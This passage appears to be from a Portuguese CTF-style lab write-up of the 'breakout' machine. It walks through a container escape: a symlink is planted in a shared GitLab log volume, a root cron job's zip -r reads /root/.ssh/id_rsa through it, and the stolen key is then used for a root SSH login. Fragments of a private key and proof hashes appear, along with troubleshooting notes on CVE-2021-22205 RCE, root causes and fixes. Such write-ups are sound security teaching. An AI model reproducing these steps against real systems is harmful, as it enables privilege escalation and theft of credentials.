timeout 130 /tmp/pspy64 -pf -i 1000 > /tmp/pspy.log 2>&1 &
grep -E 'CMD: UID=0|backup.sh|zip -r' /tmp/pspy.log | tail -30
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `wget -q` | baixa sem barra de progresso | transfere a ferramenta com pouco ruído |
| `-O` | escolhe o destino | define caminho verificável |
| `sha256sum` | calcula hash | verifica o artefato obtido |
| `chmod +x` | adiciona execução | permite iniciar o ELF |
| `timeout 130` | encerra após 130 segundos | cobre duas viradas de minuto |
| `-pf` | monitora processos e eventos de filesystem | aumenta chance de capturar comando curto |
| `-i 1000` | varredura a cada 1000 ms | suficiente para o cron observado |
| `>` | sobrescreve o log | preserva a saída do monitor |
| `2>&1` | junta stderr ao stdout | mantém toda evidência no mesmo arquivo |
| `&` | executa em background | permite continuar usando o SSH |
| `grep -E` | filtra por expressão regular | destaca root e o backup |
| `| tail -30` | mostra as últimas linhas relevantes | saída truncada — a real é maior |

### Saída obtida

```text
c93f29a5cc1347bdb90e14a12424e6469c8cfea9a20b800bc249755f0043a3bb  pspy64
2026/07/17 17:27:01 CMD: UID=0 PID=54852 | /bin/sh -c bash /opt/backups/backup.sh
2026/07/17 17:27:01 CMD: UID=0 PID=54853 | /usr/bin/zip -r /opt/backups/log_backup.zip /srv/gitlab/logs/alertmanager <diretórios intermediários omitidos; saída truncada — a real é maior> /srv/gitlab/logs/sshd
```

> Na última linha, a saída foi truncada — a real é maior. O comando completo expandiu todos os diretórios sob `/srv/gitlab/logs/*`.

### O que observar

O shell expande `*` antes de iniciar o `zip`. O processo roda como UID 0 e recursa pelos diretórios compartilhados com o contêiner. Por padrão, `zip -r` segue links simbólicos; `zip -ry` seria necessário para armazená-los apenas como links.

## Fase 9 — symlink, ZIP e chave do root

### O que fazer

> ⚠️ Este passo cria um link simbólico no volume de logs e um arquivo de chave na home de `coaran`. Use apenas no laboratório autorizado e remova ambos ao final.

```bash
# Shell remoto — contêiner, usuário git
ln -s /root/.ssh/id_rsa /var/log/gitlab/gitlab-workhorse/root_id_rsa
ls -la /var/log/gitlab/gitlab-workhorse/root_id_rsa
date -u
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ln -s` | cria link simbólico sem exigir que o alvo exista no contêiner | no host, o caminho absoluto resolve para a chave do root do host |
| origem `/root/.ssh/id_rsa` | caminho sensível do host | objetivo da exfiltração local |
| destino em `/var/log/gitlab/gitlab-workhorse/root_id_rsa` | caminho gravável pelo UID `git` e montado no host | coloca o link no alcance do cron |
| `ls -la` | mostra inclusive links e seu destino | verifica criação antes de esperar |
| `date -u` | registra o horário UTC | permite correlacionar com o cron por minuto |

### Saída obtida

```text
lrwxrwxrwx 1 git git 17 Jul 17 17:27 root_id_rsa -> /root/.ssh/id_rsa
Fri Jul 17 17:27:46 UTC 2026
```

Após `17:28`, o ZIP foi lido pelo usuário `coaran`:

> ⚠️ O redirecionamento abaixo sobrescreve `/home/coaran/root_id_rsa` caso ele já exista. Em outro ambiente, verifique o destino e escolha um nome exclusivo antes de executar.

```bash
# Shell remoto — host, usuário coaran
unzip -p /opt/backups/log_backup.zip \
  srv/gitlab/logs/gitlab-workhorse/root_id_rsa > /home/coaran/root_id_rsa
chmod 600 /home/coaran/root_id_rsa
head -2 /home/coaran/root_id_rsa
ssh-keygen -lf /home/coaran/root_id_rsa
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `unzip -p` | envia um membro do ZIP ao stdout | extrai somente a chave desejada |
| `>` | sobrescreve o arquivo de destino | grava exatamente o conteúdo arquivado |
| `chmod 600` | permite leitura/escrita apenas ao dono | OpenSSH recusa chave privada exposta |
| `head -2` | verifica cabeçalho | confirma formato OpenSSH |
| `ssh-keygen -lf` | calcula fingerprint | prova que agora é `root@breakout` |

### Saída obtida

```text
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
3072 SHA256:X1rgMVWSBlUzWErCnEamvvVocSQeRqBh+5pE6GbGpNU root@breakout (RSA)
```

### Por que funcionou

O link era “quebrado” visto do contêiner, pois apontava para o `/root` do contêiner. Entretanto, o mesmo inode aparece no host em `/srv/gitlab/logs/gitlab-workhorse/root_id_rsa`. Quando o cron root do host seguiu o link, `/root/.ssh/id_rsa` foi resolvido no namespace do host. O ZIP resultante é `0644`, então `coaran` pôde ler seu conteúdo.

## Fase 10 — provas

### Descoberta e leitura da prova de usuário

```bash
# Host remoto como coaran
ls -la /home/coaran
cat /home/coaran/local.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ls -la` | revela o nome do arquivo antes da leitura | mantém ordem e reprodutibilidade |
| `cat` | imprime o conteúdo | coleta a prova local |

### Saída obtida

```text
-rwx------ 1 coaran coaran 33 Jul 17 17:06 local.txt
bc7a0f3f3ea35aa199afcced37e404cd
```

### Login root e prova final

```bash
# Host remoto como coaran
ssh -o BatchMode=yes -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  -i /home/coaran/root_id_rsa root@127.0.0.1 \
  'id; whoami; hostname; ls -la /root; cat /root/proof.txt'
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `root@127.0.0.1` | autentica no SSH local do host | valida a chave sem nova rota de rede |
| `-i` | seleciona a chave extraída | prova o impacto do ZIP |
| aspas simples envolvendo a sequência | envia uma sequência ao shell remoto | coleta identidade, descoberta e prova |
| `;` | executa os comandos em sequência | preserva evidência mesmo se um item divergir |
| `ls -la /root` | revela `proof.txt` antes do `cat` | atende a ordem de descoberta |

### Saída obtida

```text
uid=0(root) gid=0(root) groups=0(root)
root
breakout
-rw------- 1 root root 33 Jul 17 17:06 proof.txt
db0cd159ba8bec3c849c2c2136924ec1
```

## Troubleshooting

| Sintoma real | Hipótese | Teste discriminante | Resultado / correção |
|---|---|---|---|
| `zsh: read-only variable: status` | nome reservado do zsh | renomear para `http_code` | laço de login passou a funcionar |
| PoC dizia “vulnerável”, mas sem callback | blob estático chegava ao parser sem executar corretamente | servidor HTTP + `wget /fresh-payload` | PoC que reconstrói o DjVu gerou callback real |
| `curl`, `wget`, BusyBox e Perl não chamaram de volta com o primeiro PoC | não era ausência de uma ferramenta específica | quatro payloads independentes | troca de artefato, não de comando |
| chave `mykey` recusada para root | comentário/fingerprint sugeria `coaran` | `ssh` com `BatchMode=yes` para ambos os usuários | autenticou somente como `coaran` |
| cron não aparecia em `/etc/crontab` | poderia estar no crontab privado do root | `pspy64` por mais de um minuto | confirmou UID 0 e periodicidade de um minuto |

## Causa-raiz e correções

| Vulnerabilidade | Causa-raiz | Impacto observado | Correção |
|---|---|---|---|
| Enumeração de usuários | endpoint retorna respostas distintas para existente/inexistente | descoberta de `michelle` e `root` | resposta uniforme, rate limit e monitoramento |
| Credencial fraca | senha igual ao username | login como Michelle | política de senha, MFA e bloqueio adaptativo |
| CVE-2021-22205 | imagem DjVu chega a ExifTool vulnerável e dispara avaliação Perl | RCE como `git` | atualizar GitLab para versão corrigida; para a linha 13.9, `13.9.6` ou superior |
| Segredo no volume | chave privada de `coaran` legível no volume | escape lógico do contêiner para conta do host | remover chaves de volumes, rotacionar segredo e aplicar permissões mínimas |
| Curinga + `zip -r` root | cron inclui conteúdo controlado e segue symlink | leitura de `/root/.ssh/id_rsa` | não usar glob sobre dados não confiáveis; usar lista fixa; `zip -ry`; executar com usuário sem privilégio |
| ZIP mundialmente legível | `log_backup.zip` fica `0644` | `coaran` lê conteúdo root | `umask 077`, diretório `0700`, criptografia e ACL mínima |

## Limpeza

> ⚠️ Comandos de limpeza removem somente os artefatos criados nesta exploração. Foram identificados, mas não foram executados durante a sessão para não apagar evidência antes do relatório.

**Não executado nesta máquina — alternativa didática**

```bash
# Contêiner como git
rm /var/log/gitlab/gitlab-workhorse/root_id_rsa

# Host como coaran
rm /home/coaran/root_id_rsa /tmp/pspy64 /tmp/pspy.log
```

Não remover `/var/opt/gitlab/backups/mykey`: ele já existia antes da exploração e pertence ao estado do laboratório.

## Cadeia de exploração

```text
22/SSH + 80/GitLab
 -> user enumeration: michelle, root
 -> michelle:michelle
 -> GitLab CE 13.9.1
 -> CVE-2021-22205 (DjVu -> ExifTool -> Perl qx)
 -> shell git no Docker
 -> volume GitLab compartilhado
 -> mykey -> SSH coaran no host
 -> pspy: root executa zip -r /srv/gitlab/logs/*
 -> symlink controlado pelo git aponta para /root/.ssh/id_rsa
 -> chave incorporada em log_backup.zip
 -> SSH root@127.0.0.1
 -> proof.txt
```

## Glossário

| Termo | Explicação |
|---|---|
| API | interface estruturada para comunicação com a aplicação |
| Base64 | codificação reversível de bytes em caracteres; não oferece sigilo |
| callback | conexão iniciada pelo alvo de volta ao atacante |
| cron / cronjob | agendador de comandos em sistemas Unix |
| CSRF token | valor por sessão usado para impedir requisições forjadas entre sites |
| CVE | identificador público de uma vulnerabilidade conhecida |
| Docker | tecnologia de contêiner que isola processos e filesystem por namespaces |
| DjVu | formato de documento/imagem usado para alcançar o parser vulnerável |
| ExifTool | ferramenta de leitura e escrita de metadados |
| fingerprint | hash curto que identifica uma chave criptográfica |
| glob / curinga | padrão como `*` expandido pelo shell em nomes de arquivos |
| HTTP 302 | redirecionamento; aqui diferenciou login bem-sucedido |
| MFA | autenticação multifator |
| namespace | visão isolada de recursos como filesystem, processos ou rede |
| nginx | servidor web/reverse proxy diante do GitLab |
| NSE | mecanismo de scripts do Nmap |
| PoC | prova de conceito que demonstra uma falha |
| pspy | monitor de processos Linux sem necessidade de root |
| RCE | execução remota de código |
| reverse shell | shell em que o alvo inicia a conexão ao atacante |
| SSH | protocolo de acesso remoto autenticado e criptografado |
| symlink | arquivo que referencia outro caminho |
| UID / GID | identificadores numéricos de usuário e grupo |
| VPN | túnel de rede usado para alcançar o laboratório |
| volume montado | diretório do host exposto dentro do contêiner |
| ZIP | formato de arquivo compactado; nesta configuração seguiu symlinks |

## Checklist final

- [x] Descobrir a interface e o IP real de callback pela rota.
- [x] Varredura TCP completa antes de focar na aplicação.
- [x] Comparar respostas de usuário válido e inválido.
- [x] Tratar status, corpo e redirecionamento como sinais distintos.
- [x] Confirmar versão pela aplicação, não apenas pelo enunciado.
- [x] Exigir callback bruto para provar RCE; mensagem do PoC sozinha não basta.
- [x] Confirmar identidade com `id`, hostname e diretório.
- [x] Verificar volumes quando o acesso inicial cai em contêiner.
- [x] Validar para qual usuário cada chave realmente autentica.
- [x] Observar tarefas invisíveis com `pspy` por pelo menos uma virada de minuto.
- [x] Ler globs caractere por caractere e perguntar quem controla os nomes expandidos.
- [x] Avaliar se ferramentas de backup seguem symlinks.
- [x] Descobrir flags/provas com `ls` ou `find` antes de lê-las.
- [x] Planejar limpeza e rotação de chaves após o teste.

## Auditoria obrigatória

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter | ✅ | campos obrigatórios preenchidos |
| A | A2 Índice | ✅ | âncoras para todas as fases |
| A | A3 Pré-requisitos | ✅ | ferramentas, IPs e portas listados antes da Fase 1 |
| A | A4 Como pensar | ✅ | fluxo completo antes dos comandos |
| A | A5 Glossário | ✅ | tabela ao final |
| A | A6 Checklist | ✅ | checklist operacional incluído |
| A | A7 Causa-raiz | ✅ | vulnerabilidade, impacto e correção mapeados |
| B | B1 Decisões sem suporte | ✅ | cada mudança tem hipótese, teste e saída |
| B | B2 Variáveis de shell | ✅ | variáveis aparecem somente no laço real e são explicadas |
| B | B3 Saída truncada | ✅ | toda redução está marcada |
| B | B4 Tabelas de parâmetros | ✅ | comandos novos têm tabela próxima |
| B | B5 Caminhos sem descoberta | ✅ | provas precedidas por `ls`; backup precedido por `find` |
| B | B6 Scripts externos | ✅ | PoC funcional integral; tentativa falha preservada e classificada |
| B | B7 Ações destrutivas | ✅ | symlink e limpeza têm aviso inline |
| B | B8 Fontes externas | ✅ | GitLab, CVE e GitHub têm URLs completas |
| B | B9 Operadores | ✅ | pipes, redirecionamentos, glob, Base64 e background explicados |
| B | B10 Shell local/remoto | ✅ | cada bloco rotulado por máquina e usuário |
| B | B11 Callback bruto | ✅ | HTTP bruto mostrado antes da interpretação |
| B | B12 Artefatos | ✅ | origem, hash, servidor e acionamento do pspy documentados |
| B | B13 Vetor pretendido/final | ✅ | blob estático separado do PoC que concluiu a cadeia |
| B | B14 Valores ambientais | ✅ | IP, interface e portas têm origem |
| C | C1/C2 Glossário | ✅ | acrônimos e termos do corpo cobertos |
| D | D1 Linearidade | ✅ | resultados usados somente após descoberta |
| D | D2 Flags | ✅ | `ls` precede `cat` das duas provas |
| D | D3 Transporte remoto | ✅ | transporte aparece antes dos comandos pós-callback |
| E | E1 Objetivo das ferramentas | ✅ | objetivo informado na primeira aparição |
| E | E2 Pré-requisitos x corpo | ✅ | lista cruzada com comandos reais |
| F | F1 Leitor frio | ✅ | máquina, usuário, diretório e interpretador identificados |
| F | F2 Reprodução sequencial | ✅ | listeners e artefatos surgem antes do uso |
| F | F3 Pensamento ofensivo | ✅ | observação, hipótese, teste, resultado e decisão narrados |
| F | F4 Comandos explicados | ✅ | flags, camadas e efeito esperados documentados |
